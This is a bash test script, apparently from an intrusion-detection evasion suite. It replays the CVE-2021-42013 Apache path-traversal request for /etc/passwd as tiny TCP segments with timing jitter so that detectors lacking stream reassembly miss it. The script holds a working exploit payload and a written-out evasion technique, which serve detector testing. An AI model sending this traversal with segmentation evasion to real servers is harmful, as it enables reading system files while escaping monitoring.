#!/bin/bash
# TCP SEGMENTATION suite (strict, TP): the CVE-2021-42013 traversal request is
# split into many small TCP segments (1-16 bytes each) with inter-segment gaps,
# so no single segment carries the full malicious target contiguously. An
# inline detector that inspects each segment (or a mid-stream analyzer) without
# full TCP reassembly would not see the attack signature; Apache reassembles the
# byte stream normally and serves /etc/passwd. Every case must leak root:x:.
set -u
DIR=test_seg
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
REQ=$'GET '"$TARGET"$' HTTP/1.1\r\nHost: localhost:'"$PORT"$'\r\nConnection: close\r\n\r\n'

evasion "1. Fixed-size TCP segmentation"
seg_case s1_seg_1byte   "$REQ" 1  0.005 yes
seg_case s1_seg_2byte   "$REQ" 2  0.005 yes
seg_case s1_seg_4byte   "$REQ" 4  0.005 yes
seg_case s1_seg_8byte   "$REQ" 8  0.01  yes

evasion "2. Segmentation crossing URL token boundaries"
# split so the `%%32%65` sequences and the `.` path markers are carved across
# segment boundaries (an analyzer that only decodes whole segments misses them)
seg_case s2_seg_hex_boundary "$REQ" 5 0.005 yes
seg_case s2_seg_path_carve   "$REQ" 3 0.005 yes

evasion "3. Segmented headers + full URL in last segment"
# benign-looking headers arrive segment-by-segment; the traversal URL lands in
# the final segment (mimics a legit page fetch whose URL happens to be long)
seg_case s3_headers_then_url "$REQ" 16 0.02 yes

evasion "4. Interleaved timing gaps (varied inter-segment delay)"
seg_case s4_seg_delay_jitter "$REQ" 6 0.03 yes

finish